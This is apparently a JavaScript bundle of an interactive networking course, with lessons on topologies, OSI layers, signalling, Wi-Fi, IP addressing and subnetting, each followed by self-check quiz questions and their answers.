${s('Next you could write the report to a file (<code>open("report.txt", "w").write(...)</code>) and run the script every morning with <code>cron</code>.')}

<h2 id="next">On your own computer</h2>
${a("python-local",["Installed Python locally and ran <code>python3 --version</code>","Saved the log analyser as <code>logscan.py</code> and ran it in the VM on the real auth.log","Ran the port checker against your own VM","Extended one of the projects (e.g. report to a file, ports as argument)"])}

${e("Going further with libraries",`
<p>Python's strength is its libraries: <strong>requests</strong> for HTTP requests (e.g. your own tests against the Juice Shop), <strong>scapy</strong> for building and reading your own packets, <strong>ipaddress</strong> (built in) for subnet maths. Install with <code>pip install requests</code> – ideally in a virtual environment: <code>python3 -m venv .venv</code>.</p>`)}
`,checks:[{after:"logs",q:"What does fails[ip] = fails.get(ip, 0) + 1 do?",a:["Counts the IP up by one, even if it is new","Deletes the IP","Resets the counter to 1"],c:0,why:"get returns 0 if the IP is not in the dictionary yet."},{after:"ports",q:"Whom may you scan with your port checker?",a:["Only your own devices or with permission","Any public IP","The school website"],c:0,why:"Scanning other people's systems can be illegal."},{after:"report",q:'What does Counter(["a","b","a"]).most_common(1) return?',a:['[("a", 2)]','["a"]',"2"],c:0,why:"most_common(n) returns the n most frequent (value, count) pairs."}],quiz:[{q:"What does connect_ex(...) == 0 mean in the port check?",a:["The TCP connection worked – the port is open","The port is closed","The host does not exist","A timeout"],c:0,why:"connect_ex returns 0 on success, otherwise an error code."},{q:"Why does reading /var/log/auth.log need sudo?",a:["Only root may read the log","Python always needs sudo","The file is encrypted","It does not need sudo"],c:0,why:"Logs with login data are protected for good reason."},{q:"What is python3 -m venv .venv for?",a:["Creating a separate environment for a project's packages","Starting a VPN","Uninstalling Python","Encrypting the code"],c:0,why:"That way packages of different projects do not get in each other's way."},{q:"Which tool blocks attackers automatically based on logs?",a:["fail2ban","Wireshark","Burp","grep"],c:0,why:"fail2ban reads logs and blocks IPs with too many failures via the firewall."}]}],l=[{id:"what-is-a-network",level:"foundations",icon:"🕸️",color:"#5cf2c2",minutes:8,title:"What is a network?",summary:"Nodes, links, topologies — and why the Internet is a network of networks.",body:`
<h2 id="nodes-links">Nodes and links</h2>
<p>A <strong>network</strong> is just a set of devices (<strong>nodes</strong>) connected by <strong>links</strong> so they can exchange data. Your phone, a laptop, a smart bulb, a server in a data center and the router on your shelf are all nodes. Links can be copper cables, glass fibre, or radio waves (Wi‑Fi, 5G).</p>
${t("Think of a road system. Houses are nodes, roads are links, and the letters and parcels moving between houses are the <em>data</em>. Networking is everything that makes sure each parcel reaches the right door — even if a road is closed.")}
<p>Every network, from two laptops on a cable to the global Internet, answers the same questions:</p>
<ul>
  <li><strong>Addressing</strong> — how do I name the destination?</li>
  <li><strong>Forwarding</strong> — which link should this piece of data take next?</li>
  <li><strong>Sharing</strong> — how do many conversations share the same links?</li>
  <li><strong>Reliability</strong> — what happens when something breaks or data gets lost?</li>
</ul>

<h2 id="topologies">Topologies: the shape of a network</h2>
<p>A <strong>topology</strong> describes how nodes are wired together. Each shape trades cost against resilience. Play with them below: pick a layout, then <em>click a link to cut it</em> and watch which nodes can still reach each other.</p>
<div data-widget="topology"></div>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Topology</th><th>Pros</th><th>Cons</th><th>Where you see it</th></tr>
<tr><td>Bus</td><td>Cheap, simple</td><td>One break splits everything; collisions</td><td>Early Ethernet (coax)</td></tr>
<tr><td>Star</td><td>Easy to manage; one bad cable affects one node</td><td>The centre is a single point of failure</td><td>Your home Wi‑Fi, office switches</td></tr>
<tr><td>Ring</td><td>Predictable; can survive one break if bidirectional</td><td>Two breaks partition it</td><td>Metro fibre rings, Token Ring</td></tr>
<tr><td>Mesh</td><td>Very resilient, many paths</td><td>Expensive: n(n−1)/2 links for full mesh</td><td>Internet backbone, data centres</td></tr>
</table></div>

<h2 id="lan-wan">LAN, WAN and the Internet</h2>
<p>A <strong>LAN</strong> (Local Area Network) covers a home, office or campus — usually one organisation owns it. A <strong>WAN</strong> (Wide Area Network) spans cities or continents. The <strong>Internet</strong> is a gigantic network <em>of</em> networks: tens of thousands of independently run networks (called <strong>Autonomous Systems</strong>) that agree to exchange traffic.</p>
${s("Your home network is a LAN. Your Internet Service Provider (ISP) connects that LAN to its own network, which connects to other ISPs, cloud providers and content networks — and that interconnected web is the Internet.")}

<h2 id="packets">Packet switching</h2>
<p>Old telephone networks used <strong>circuit switching</strong>: a call reserved a dedicated path for its whole duration. The Internet uses <strong>packet switching</strong>: data is chopped into small chunks called <strong>packets</strong>, each carrying its own destination address. Routers forward packets independently, so many conversations share links efficiently and traffic can flow around failures.</p>
${t("Circuit switching is booking an entire train for one passenger. Packet switching is everyone sharing buses, each passenger holding a ticket with their destination.")}

${e("Measuring networks: bandwidth, latency, jitter and loss",`
<p>Four numbers describe how a path "feels":</p>
<ul>
<li><strong>Bandwidth / throughput</strong> — how many bits per second can flow (Mbps, Gbps). Bandwidth is the capacity; throughput is what you actually get.</li>
<li><strong>Latency</strong> — how long one bit takes to get there. It is the sum of <em>propagation</em> (distance ÷ speed of light in the medium, ~200 000 km/s in fibre), <em>transmission</em> (packet size ÷ link rate), <em>processing</em> and <em>queuing</em> delay.</li>
<li><strong>Jitter</strong> — variation in latency. Bad for voice and video.</li>
<li><strong>Packet loss</strong> — the share of packets that never arrive, usually because a queue overflowed.</li>
</ul>
<p>The <strong>bandwidth‑delay product</strong> (bandwidth × round‑trip time) tells you how many bits are "in flight" on a path. A 1 Gbps link with 80 ms RTT holds 10 MB in flight — which is why TCP needs large windows on long fat pipes.</p>
<pre class="code"><span class="c"># propagation delay Paris → New York (~5 800 km of fibre)</span>
5 800 km ÷ 200 000 km/s ≈ <span class="n">29 ms</span> one way  →  ~58 ms RTT minimum</pre>
<p>No amount of money beats physics: the speed of light sets a floor on latency, which is why CDNs put servers close to you.</p>
`)}
${e("Graph theory view: why meshes survive",`
<p>A network is a <strong>graph</strong> G = (V, E). Resilience is about <em>connectivity</em>: the <strong>edge connectivity</strong> λ(G) is the minimum number of links you must cut to split the graph. A star has λ = 1 (cut any spoke, isolate a leaf). A ring has λ = 2. A full mesh of n nodes has λ = n − 1.</p>
<p>Real backbones aim for λ ≥ 2 between every pair of sites, often using physically diverse fibre paths — two cables in the same trench are really one link when a digger arrives.</p>`)}
`,checks:[{after:"nodes-links",q:"In the road-system picture, what are the links?",a:["The houses","The roads","The parcels"],c:1,why:"Houses are the nodes, roads are the links and the parcels are the data."},{after:"topologies",q:"Which topology is cheap but splits completely when one cable breaks?",a:["Bus","Star","Mesh"],c:0,why:"All nodes hang on one shared cable, so a single break cuts the network in two."},{after:"lan-wan",q:"Your home network is a…",a:["WAN","LAN","Autonomous System"],c:1,why:"It covers one home and one owner runs it: a Local Area Network."},{after:"packets",q:"Which kind of switching reserves a fixed path for the whole call?",a:["Packet switching","Circuit switching","Layer switching"],c:1,why:"Old telephone networks booked a dedicated circuit; the Internet shares links with packets."}],quiz:[{q:"Which topology has a single point of failure at its centre?",a:["Mesh","Star","Ring","None of them"],c:1,why:"In a star every node talks through the central switch/hub — if it fails, everyone is cut off."},{q:"What is the key idea of packet switching?",a:["A dedicated path is reserved per conversation","Data is split into independently forwarded chunks","All nodes share a single cable","Only one device can send at a time"],c:1,why:"Packets each carry their destination and share links with other traffic; no path is reserved."},{q:"How many links does a full mesh of 6 nodes need?",a:["6","12","15","36"],c:2,why:"n(n−1)/2 = 6×5/2 = 15."}]},{id:"layers",level:"foundations",icon:"🧅",color:"#8b7bff",minutes:10,title:"Layers: OSI & TCP/IP",summary:"Why networking is built as a stack, and how data gets wrapped in headers.",body:`
<h2 id="why-layers">Why layers?</h2>
<p>Networking is a huge problem: electrical signals, addressing, routing across the planet, reliable delivery, encryption, web pages. Instead of one monster program, we split the job into <strong>layers</strong>. Each layer offers a service to the one above and uses the one below — and you can swap one layer's implementation (Wi‑Fi instead of Ethernet) without touching the others.</p>
${t("Sending a gift abroad: you write a card (application), put it in a box (transport), add a shipping label with the address (network), the courier loads it into a truck for the next depot (data link), and the truck drives on the road (physical). Each worker only cares about their own step.")}

<h2 id="models">The OSI model vs. TCP/IP</h2>
<p>The <strong>OSI model</strong> has seven layers and is a great vocabulary. The Internet actually runs the simpler <strong>TCP/IP model</strong> (4 layers), but engineers still say "layer 2 switch" or "layer 7 load balancer" using OSI numbers. Click a layer to explore it, then hit <em>Send</em> to watch encapsulation.</p>
<div data-widget="osi"></div>
<p>A classic mnemonic, top to bottom: <strong>A</strong>ll <strong>P</strong>eople <strong>S</strong>eem <strong>T</strong>o <strong>N</strong>eed <strong>D</strong>ata <strong>P</strong>rocessing.</p>

<h2 id="encapsulation">Encapsulation</h2>
<p>As data goes <em>down</em> the stack on the sender, each layer adds its own <strong>header</strong> (and the link layer also a trailer). The unit of data has a different name at each layer — its <strong>PDU</strong> (Protocol Data Unit):</p>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Layer</th><th>PDU</th><th>Key address</th><th>Typical device</th></tr>
<tr><td>Application (7–5)</td><td>Data / message</td><td>URL, hostname</td><td>Server, browser</td></tr>
<tr><td>Transport (4)</td><td>Segment (TCP) / Datagram (UDP)</td><td>Port number</td><td>Firewall, load balancer</td></tr>
<tr><td>Network (3)</td><td>Packet</td><td>IP address</td><td>Router</td></tr>
<tr><td>Data link (2)</td><td>Frame</td><td>MAC address</td><td>Switch, access point</td></tr>
<tr><td>Physical (1)</td><td>Bits / symbols</td><td>—</td><td>Cable, NIC, repeater</td></tr>
</table></div>
<p>The receiver does the reverse — <strong>decapsulation</strong> — each layer reading and stripping its own header before handing the payload up.</p>
${s("Routers work at layer 3: they strip the old frame, look at the IP header, and wrap the packet in a <em>new</em> frame for the next link. The IP addresses stay the same end‑to‑end; the MAC addresses change at every hop.")}

${e("What actually is in a header? Real byte layouts",`
<p>Here is an IPv4 header — 20 bytes without options — the most important 160 bits on the Internet:</p>
<pre class="code"> 0                   1                   2                   3
 0 1 2 3 4 5 6 7 8 9 0 1 2 3 4 5 6 7 8 9 0 1 2 3 4 5 6 7 8 9 0 1
+-------+-------+---------------+-------------------------------+
|<span class="k">Version</span>|  <span class="k">IHL</span>  |  DSCP / ECN   |         <span class="k">Total Length</span>          |
+-------+-------+---------------+-----+-------------------------+
|        Identification         |Flags|     Fragment Offset     |
+---------------+---------------+-----+-------------------------+
|  <span class="n">Time to Live</span> |   <span class="s">Protocol</span>    |        Header Checksum        |
+---------------+---------------+-------------------------------+
|                     <span class="s">Source IP Address</span>                         |
+---------------------------------------------------------------+
|                  <span class="s">Destination IP Address</span>                       |
+---------------------------------------------------------------+</pre>
<ul>
<li><strong>TTL</strong> is decremented by every router; at 0 the packet is dropped (prevents infinite loops — and makes <code>traceroute</code> possible).</li>
<li><strong>Protocol</strong> tells the receiver which transport header follows: 6 = TCP, 17 = UDP, 1 = ICMP.</li>
<li>An Ethernet frame adds 14 bytes of header (dest MAC, src MAC, EtherType) and a 4‑byte CRC trailer.</li>
</ul>
<p>Overhead adds up: a 1 500‑byte Ethernet payload carrying TCP/IPv4 leaves at most 1 460 bytes (the <strong>MSS</strong>) for your data.</p>`)}
${e("Where the model breaks: tunnels, TLS and QUIC",`
<p>Layers are a model, not a law. A VPN puts an entire IP packet <em>inside</em> another IP packet (layer 3 in layer 3). TLS sits awkwardly between transport and application. <strong>QUIC</strong> (used by HTTP/3) implements reliability and encryption on top of UDP in user space — blurring layers 4–7. VXLAN carries layer‑2 Ethernet frames inside UDP so data centres can stretch LANs across routed networks.</p>
<p>The useful lesson: think of each protocol as <em>"what does it need from below, what does it offer above"</em>, not which box it fits in.</p>`)}
`,checks:[{after:"why-layers",q:"What is the big advantage of layers?",a:["A layer can be swapped without touching the others","Data gets smaller","You need fewer devices"],c:0,why:"Wi‑Fi can replace Ethernet below IP, and nothing above has to change."},{after:"models",q:"Which model does the Internet actually run on?",a:["OSI with 7 layers","TCP/IP with 4 layers","One single layer"],c:1,why:"OSI is the shared vocabulary (“layer 7”), but the protocols follow the 4-layer TCP/IP model."},{after:"encapsulation",q:"What is the data unit called at the network layer?",a:["Frame","Packet","Segment"],c:1,why:"Layer 3 carries packets with IP addresses; frames are layer 2, segments layer 4."}],quiz:[{q:"At which layer do routers make forwarding decisions?",a:["Layer 2 — Data link","Layer 3 — Network","Layer 4 — Transport","Layer 7 — Application"],c:1,why:"Routers read the IP (network-layer) destination address to choose the next hop."},{q:"What is the PDU called at the data link layer?",a:["Segment","Packet","Frame","Bit"],c:2,why:"Layer 2 carries frames, addressed with MAC addresses."},{q:"As a packet crosses three routers, which addresses change at each hop?",a:["IP addresses","MAC addresses","Port numbers","None"],c:1,why:"Each link gets a fresh frame with new source/destination MACs; IPs stay end-to-end (ignoring NAT)."}]},{id:"bits-on-the-wire",level:"foundations",icon:"〰️",color:"#ffd166",minutes:7,title:"Bits on the wire",summary:"How 0s and 1s become voltage, light and radio waves — the physical layer.",body:`
<h2 id="signals">From bits to signals</h2>
<p>Everything above eventually becomes a <strong>signal</strong>: voltage changes on copper, pulses of light in fibre, or modulated radio waves in the air. The physical layer defines how a 0 and a 1 look, how fast they're sent (the <strong>symbol rate</strong>), and how sender and receiver stay in sync.</p>
<div data-widget="signal"></div>
<h3>Line codes</h3>
<ul>
<li><strong>NRZ</strong> (Non‑Return‑to‑Zero): high = 1, low = 0. Simple, but a long run of identical bits has no transitions, so the receiver's clock can drift.</li>
<li><strong>Manchester</strong>: every bit has a transition in the middle (low→high = 1). Self‑clocking, used by 10 Mbps Ethernet, but needs double the bandwidth.</li>
<li><strong>PAM‑4</strong>: four voltage levels carry <em>two</em> bits per symbol. Used by modern 100–400 Gbps links.</li>
</ul>

<h2 id="media">Media: copper, fibre, radio</h2>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Medium</th><th>Typical speed</th><th>Reach</th><th>Notes</th></tr>
<tr><td>Twisted pair (Cat6)</td><td>1–10 Gbps</td><td>100 m</td><td>Twisting cancels interference</td></tr>
<tr><td>Single-mode fibre</td><td>10 Gbps – 800 Gbps+</td><td>10–80 km+ per span</td><td>Immune to EM noise, undersea cables</td></tr>
<tr><td>Wi‑Fi 6/7</td><td>Hundreds of Mbps – multi Gbps</td><td>Tens of metres</td><td>Shared medium, interference, half‑duplex</td></tr>
<tr><td>5G / LTE</td><td>10s – 1000s Mbps</td><td>km</td><td>Licensed spectrum, managed by carriers</td></tr>
</table></div>
${s("<strong>Duplex</strong>: full‑duplex links send both ways at once (modern switched Ethernet). Half‑duplex media (classic Wi‑Fi, walkie‑talkies) must take turns, which is why they need rules for who talks when.")}

<h2 id="sharing">Sharing the medium</h2>
<p>When several devices share one medium they must avoid talking over each other. Classic Ethernet used <strong>CSMA/CD</strong> ("listen, send, and if you detect a collision, back off a random time"). Wi‑Fi uses <strong>CSMA/CA</strong>: radios can't hear collisions while transmitting, so they wait random back‑offs <em>before</em> sending and require acknowledgements.</p>

${e("Shannon, noise and why Wi‑Fi slows down far from the router",`
<p>Claude Shannon proved the maximum error‑free rate of a channel:</p>
<pre class="code">C = B · log₂(1 + S/N)
<span class="c"># C = capacity (bit/s), B = bandwidth (Hz), S/N = signal-to-noise ratio</span>
<span class="c"># 20 MHz Wi-Fi channel at SNR 30 dB (S/N = 1000):</span>
C ≈ 20e6 × log₂(1001) ≈ <span class="n">199 Mbit/s</span></pre>
<p>As you walk away from the access point, the signal weakens, SNR drops, and the radio switches to more robust (slower) <strong>modulation and coding schemes</strong> — e.g. from 1024‑QAM (10 bits/symbol) down to BPSK (1 bit/symbol). Wider channels (more B) and MIMO (multiple parallel spatial streams) are how Wi‑Fi gets faster.</p>`)}
${e("Error detection: parity, checksums and CRC",`
<p>Noise flips bits. Each layer adds redundancy to <em>detect</em> corruption: Ethernet appends a 32‑bit <strong>CRC</strong> (cyclic redundancy check) — polynomial division over the frame that catches all burst errors up to 32 bits. IP and TCP use a simpler 16‑bit ones'‑complement checksum. Corrupted frames are silently dropped; it's up to higher layers (like TCP) to notice and retransmit.</p>
<p>Some links go further with <strong>forward error correction</strong> (FEC) — sending enough redundancy to <em>repair</em> errors without retransmission, essential for 400G optics and deep‑space probes.</p>`)}
`,checks:[{after:"signals",q:"What is the weakness of NRZ?",a:["Long runs of equal bits have no transitions, so clocks drift","It needs four voltage levels","It only works on fibre"],c:0,why:"Without level changes the receiver can lose count of how many bits went by."},{after:"media",q:"Which medium is immune to electromagnetic interference?",a:["Twisted-pair copper","Fibre","Wi‑Fi"],c:1,why:"Fibre carries light, not electricity, so motors and radio noise can’t disturb it."},{after:"sharing",q:"What does classic Ethernet do after detecting a collision?",a:["Waits a random time, then tries again","Drops the data for good","Switches to radio"],c:0,why:"CSMA/CD: listen, send, and on a collision back off for a random time."}],quiz:[{q:"Why does Manchester encoding make clock recovery easy?",a:["It uses four voltage levels","Every bit contains a transition","It never sends zeros","It runs on fibre only"],c:1,why:"The guaranteed mid-bit transition lets the receiver resynchronise its clock on every bit."},{q:"Which access method does Wi‑Fi use?",a:["CSMA/CD","CSMA/CA","Token passing","Circuit switching"],c:1,why:"Radios can’t detect collisions while sending, so Wi‑Fi avoids them (Collision Avoidance) and uses ACKs."},{q:"PAM-4 sends how many bits per symbol?",a:["1","2","4","8"],c:1,why:"Four levels = log₂(4) = 2 bits per symbol."}]},{id:"wifi",level:"foundations",icon:"📶",color:"#4cc9ff",minutes:10,title:"Wi‑Fi & wireless",summary:"Radio, channels, signal strength and why your Wi‑Fi is slow in the bedroom.",body:`
<h2 id="radio">Networking over radio</h2>
<p><strong>Wi‑Fi</strong> (IEEE 802.11) carries Ethernet‑like frames over radio waves. Your laptop and the <strong>access point</strong> (AP) take turns talking on a shared <strong>channel</strong>, a slice of the 2.4 GHz, 5 GHz or 6 GHz band. Unlike a cable, the air is shared with neighbours, microwaves and Bluetooth, and walls absorb the signal.</p>
${t('Wi‑Fi is a conversation in a busy café. The further apart you sit, the louder you have to speak and the slower you talk so you’re understood. If the next table uses the same "channel", you keep interrupting each other.')}

<h2 id="signal">Signal strength: RSSI and SNR</h2>
<p>Signal strength is measured in <strong>dBm</strong>, a logarithmic scale where −30 dBm is excellent and −90 dBm is barely there. What really matters is the <strong>SNR</strong> (signal‑to‑noise ratio): how far the signal stands above the background noise (about −95 dBm). A higher SNR lets the radio use denser modulation and get more bits per second.</p>
<p>Drag the laptop and the access points around the flat below. Walls cost signal, distance costs signal, and two APs on the same channel step on each other.</p>
<div data-widget="wifi"></div>
<div class="tbl-wrap"><table class="tbl">
<tr><th>RSSI</th><th>Quality</th><th>What you’ll notice</th></tr>
<tr><td>−30 to −55 dBm</td><td>Excellent</td><td>Top speeds, 4K streaming, big downloads</td></tr>
<tr><td>−55 to −67 dBm</td><td>Good</td><td>Video calls are fine</td></tr>
<tr><td>−67 to −75 dBm</td><td>Fair</td><td>Browsing OK, calls may stutter</td></tr>
<tr><td>below −80 dBm</td><td>Poor</td><td>Drops, retries, very low rates</td></tr>
</table></div>

<h2 id="bands">Bands and channels</h2>
<ul>
<li><strong>2.4 GHz</strong>: long range and passes walls well, but crowded and slow. Only channels <strong>1, 6 and 11</strong> don’t overlap.</li>
<li><strong>5 GHz</strong>: many more channels and much faster, but shorter range.</li>
<li><strong>6 GHz</strong> (Wi‑Fi 6E/7): huge clean spectrum and very wide channels, but the shortest range.</li>
</ul>
${s("When two networks share a channel they don’t add up, they <em>split</em> the airtime. Picking a different non‑overlapping channel often helps more than buying a faster router.")}

<h2 id="joining">How a device joins</h2>
<ol>
<li><strong>Scan</strong>: listen for <em>beacons</em> (APs announce their SSID about 10 times per second).</li>
<li><strong>Authenticate & associate</strong> with the chosen AP.</li>
<li><strong>WPA2/WPA3 4‑way handshake</strong>: derive encryption keys from the password without sending it.</li>
<li><strong>DHCP</strong>: get an IP address, then you’re online.</li>
</ol>

${e("Wi‑Fi generations and what actually made them faster",`
<div class="tbl-wrap"><table class="tbl">
<tr><th>Name</th><th>Standard</th><th>Key tricks</th></tr>
<tr><td>Wi‑Fi 4</td><td>802.11n</td><td>MIMO (multiple antennas), 40 MHz channels</td></tr>
<tr><td>Wi‑Fi 5</td><td>802.11ac</td><td>256‑QAM, 80/160 MHz, downlink MU‑MIMO</td></tr>
<tr><td>Wi‑Fi 6/6E</td><td>802.11ax</td><td>OFDMA (many users per transmission), 1024‑QAM, 6 GHz band, target wake time</td></tr>
<tr><td>Wi‑Fi 7</td><td>802.11be</td><td>320 MHz channels, 4096‑QAM, multi‑link operation across bands</td></tr>
</table></div>
<p>The theme: more <em>bandwidth</em> (wider channels), more <em>bits per symbol</em> (denser QAM, which needs high SNR), more <em>parallel streams</em> (MIMO), and better <em>sharing</em> (OFDMA). Range barely improved; physics didn’t change.</p>`)}
${e("The hidden node problem and RTS/CTS",`
<p>Laptops A and B can both hear the AP but not each other (a wall between them). Both sense a "free" channel and transmit at once, so their frames collide <em>at the AP</em>. The fix is <strong>RTS/CTS</strong>: a station asks "Request To Send", and the AP answers "Clear To Send" so loudly that every station hears it and stays quiet. It costs airtime, so it’s used for larger frames.</p>`)}
${e("Wi‑Fi security: WEP → WPA2 → WPA3",`
<p><strong>WEP</strong> was broken in minutes. <strong>WPA2‑PSK</strong> uses a 4‑way handshake, but anyone who captures it can try to guess the password offline (a dictionary attack). <strong>WPA3‑SAE</strong> uses a password‑authenticated key exchange (Dragonfly), which stops offline guessing and gives forward secrecy. Enterprise networks use <strong>802.1X</strong> with a per‑user login through a RADIUS server instead of one shared password.</p>`)}
`,checks:[{after:"radio",q:"What does your Wi‑Fi share with the neighbours, microwaves and Bluetooth?",a:["The radio channel in the air","Its IP address","Its password"],c:0,why:"Radio is a shared medium: everyone on the same frequencies has to take turns."},{after:"signal",q:"What matters more than raw signal strength?",a:["SNR: how far the signal is above the noise","The network name","The router brand"],c:0,why:"A strong signal in a noisy place is still hard to understand; SNR decides the speed."},{after:"bands",q:"Which band reaches furthest through walls?",a:["2.4 GHz","5 GHz","6 GHz"],c:0,why:"Lower frequencies pass walls better, at the cost of speed and crowding."},{after:"joining",q:"Which step creates the encryption keys without sending the password?",a:["Scanning for beacons","The 4-way handshake","DHCP"],c:1,why:"Both sides prove they know the password and derive fresh keys from it."}],quiz:[{q:"Which 2.4 GHz channels don’t overlap?",a:["1, 2, 3","1, 6, 11","1, 7, 13","All of them"],c:1,why:"Each channel is ~20 MHz wide but spaced 5 MHz apart, so only 1, 6 and 11 are clear of each other."},{q:"Which RSSI is the strongest signal?",a:["−85 dBm","−70 dBm","−45 dBm","−95 dBm"],c:2,why:"dBm values closer to zero are stronger; −45 dBm is excellent."},{q:"Why does speed drop far from the access point?",a:["The router throttles you","Lower SNR forces slower, more robust modulation","DHCP renews","IP packets get bigger"],c:1,why:"With less margin above the noise, the radio must use fewer bits per symbol to stay error-free."}]},{id:"ip-addresses",level:"core",icon:"🔢",color:"#4cc9ff",minutes:10,title:"IP addresses & binary",summary:"IPv4 in binary, network vs host part, private ranges and a peek at IPv6.",body:`
<h2 id="what-ip">What is an IP address?</h2>
<p>An <strong>IPv4 address</strong> is a 32‑bit number that identifies an interface on a network. We write it as four <strong>octets</strong> (8 bits each) in decimal, separated by dots: <code>192.168.1.42</code>. Each octet ranges 0–255 because 8 bits can count to 2⁸ − 1 = 255.</p>
<p>Flip the bits below and watch the address change. Each bit is worth a power of two: 128, 64, 32, 16, 8, 4, 2, 1.</p>
<div data-widget="bits"></div>

<h2 id="net-host">Network part and host part</h2>
<p>Every address is split into a <strong>network prefix</strong> (which network you're on) and a <strong>host part</strong> (which device on that network). The split is written in <strong>CIDR</strong> notation: <code>192.168.1.42/24</code> means "the first 24 bits are the network". Devices with the same prefix are on the same local network and can talk directly; anything else goes to the <strong>default gateway</strong> (your router).</p>
${t('An IP is like a street address. The prefix is the street ("Rue de la Paix"), the host part is the house number. The postman (router) only needs the street to get close; the last few metres use the number.')}

<h2 id="special">Special ranges you should know</h2>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Range</th><th>Meaning</th></tr>
<tr><td><code>10.0.0.0/8</code>, <code>172.16.0.0/12</code>, <code>192.168.0.0/16</code></td><td>Private (RFC 1918) — not routed on the public Internet; used behind NAT</td></tr>
<tr><td><code>127.0.0.0/8</code></td><td>Loopback — <code>127.0.0.1</code> is "this machine"</td></tr>
<tr><td><code>169.254.0.0/16</code></td><td>Link‑local — self‑assigned when DHCP fails</td></tr>
<tr><td><code>100.64.0.0/10</code></td><td>Carrier‑grade NAT (ISPs)</td></tr>
<tr><td><code>224.0.0.0/4</code></td><td>Multicast</td></tr>
<tr><td><code>255.255.255.255</code></td><td>Limited broadcast</td></tr>
</table></div>

<h2 id="dhcp">How you get an address: DHCP</h2>
<p>When your laptop joins Wi‑Fi it has no IP yet. It broadcasts a <strong>DHCP</strong> request and a server (usually your router) leases it an address, subnet mask, default gateway and DNS servers. The four messages spell <strong>DORA</strong>: <em>Discover → Offer → Request → Acknowledge</em>.</p>

${e("IPv6: 128 bits and no more NAT (in theory)",`
<p>IPv4 has only ~4.3 billion addresses — exhausted since 2011–2019 depending on the region. <strong>IPv6</strong> uses 128‑bit addresses, written as eight groups of 16 bits in hex:</p>
<pre class="code">2001:0db8:0000:0000:0000:ff00:0042:8329
<span class="c"># drop leading zeros, compress one run of zero groups with ::</span>
2001:db8::ff00:42:8329</pre>
<ul>
<li>The usual LAN prefix is a <strong>/64</strong> — 18 quintillion addresses per subnet.</li>
<li>Hosts can configure themselves with <strong>SLAAC</strong> (stateless autoconfiguration) from router advertisements.</li>
<li>ARP is replaced by <strong>Neighbor Discovery</strong> (ICMPv6). There's no broadcast — only multicast.</li>
<li><code>::1</code> is loopback; <code>fe80::/10</code> is link‑local; <code>2000::/3</code> is global unicast.</li>
</ul>
<p>Most networks today run <strong>dual stack</strong> — both IPv4 and IPv6 at once — and clients prefer IPv6 with "Happy Eyeballs" racing the two.</p>`)}
${e('Classful history: why you still hear "Class C"',`
<p>Before 1993, address size was fixed by the first bits: Class A (<code>0xxx</code>, /8), Class B (<code>10xx</code>, /16), Class C (<code>110x</code>, /24). It wasted enormous blocks — an organisation needing 300 hosts got a Class B with 65 534. <strong>CIDR</strong> (Classless Inter‑Domain Routing) let prefixes be any length and allowed <em>aggregation</em> of routes, which saved the Internet routing table from exploding. "Class C" today is just slang for a /24.</p>`)}
`,checks:[{after:"what-ip",q:"How many bits does an IPv4 address have?",a:["8","32","128"],c:1,why:"Four octets of 8 bits each: 32 bits. (128 is IPv6.)"},{after:"net-host",q:"In 192.168.1.42/24, how many bits are the network part?",a:["24","8","42"],c:0,why:"The /24 says the first 24 bits name the network; the last 8 the host."},{after:"special",q:"What is 127.0.0.1?",a:["Your router","This machine itself (loopback)","A public DNS server"],c:1,why:"The loopback range 127.0.0.0/8 always means “this computer”."},{after:"dhcp",q:"Besides an IP address, what does DHCP hand out?",a:["Subnet mask, gateway and DNS servers","The MAC address","The Wi‑Fi password"],c:0,why:"The lease contains everything needed to get online."}],quiz:[{q:"What is 11000000 in decimal?",a:["128","192","224","240"],c:1,why:"128 + 64 = 192."},{q:"Which address is private?",a:["8.8.8.8","172.20.1.5","172.40.1.5","193.168.0.1"],c:1,why:"172.16.0.0/12 covers 172.16.x.x – 172.31.x.x; 172.20.1.5 is inside it."},{q:"What does DORA stand for in DHCP?",a:["Detect, Open, Route, Accept","Discover, Offer, Request, Acknowledge","Deliver, Organize, Reply, Assign","Domain, Origin, Resolve, Answer"],c:1,why:"The four DHCP messages: Discover, Offer, Request, Acknowledge."}]},{id:"subnetting",level:"core",icon:"🧮",color:"#ff7a45",minutes:12,title:"Subnetting",summary:"Masks, network & broadcast addresses, and carving networks into pieces.",body:`
<h2 id="masks">Subnet masks</h2>
<p>The prefix length can also be written as a <strong>subnet mask</strong>: 1s for network bits, 0s for host bits. <code>/24</code> = <code>11111111.11111111.11111111.00000000</code> = <code>255.255.255.0</code>. A bitwise AND between an IP and its mask gives the <strong>network address</strong>.</p>
<pre class="code">  192.168.  1. 42   11000000.10101000.00000001.<span class="s">00101010</span>
& 255.255.255.  0   11111111.11111111.11111111.<span class="c">00000000</span>
= 192.168.  1.  0   <span class="k">network address</span></pre>

<h2 id="calc">The subnet calculator</h2>
<p>Type any address and prefix. Watch the network bits (violet) and host bits (mint) and how the address range changes as you slide the prefix.</p>
<div data-widget="subnet"></div>

<h2 id="rules">Rules of thumb</h2>
<ul>
<li>A /<em>n</em> has 2<sup>(32−n)</sup> addresses. Subtract 2 for usable hosts — the first is the <strong>network address</strong>, the last is the <strong>broadcast address</strong>.</li>
<li>Each extra prefix bit halves the size: /24 = 256, /25 = 128, /26 = 64, /27 = 32, /28 = 16, /29 = 8, /30 = 4.</li>
<li>Subnet boundaries are multiples of the block size. In a /26 (block 64) the networks start at .0, .64, .128, .192.</li>
<li><code>/31</code> is allowed on point‑to‑point links (2 hosts, no broadcast); <code>/32</code> is a single host route.</li>
</ul>
${t("Subnetting is cutting a pizza. The /24 is the whole pizza with 256 slices of address space; each extra bit of prefix cuts every piece in half.")}

<h2 id="why-subnet">Why subnet at all?</h2>
<p>Smaller broadcast domains mean less noise; separate subnets for guests, cameras and servers let you put firewalls between them; and good address plans let routers <strong>summarise</strong> many subnets into one route.</p>
<h2 id="practice">Practice</h2>
<p>Ready? Find the network address, broadcast and host count. Each correct answer earns XP.</p>
<div data-widget="subnet-practice"></div>

${e("VLSM: variable-length subnetting step by step",`
<p>Given <code>10.0.0.0/24</code>, allocate subnets for 100, 50, 20 and 2 hosts. Always allocate the <strong>largest first</strong> so blocks stay aligned:</p>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Need</th><th>Block</th><th>Prefix</th><th>Subnet</th><th>Usable range</th></tr>
<tr><td>100</td><td>128</td><td>/25</td><td>10.0.0.0/25</td><td>.1 – .126</td></tr>
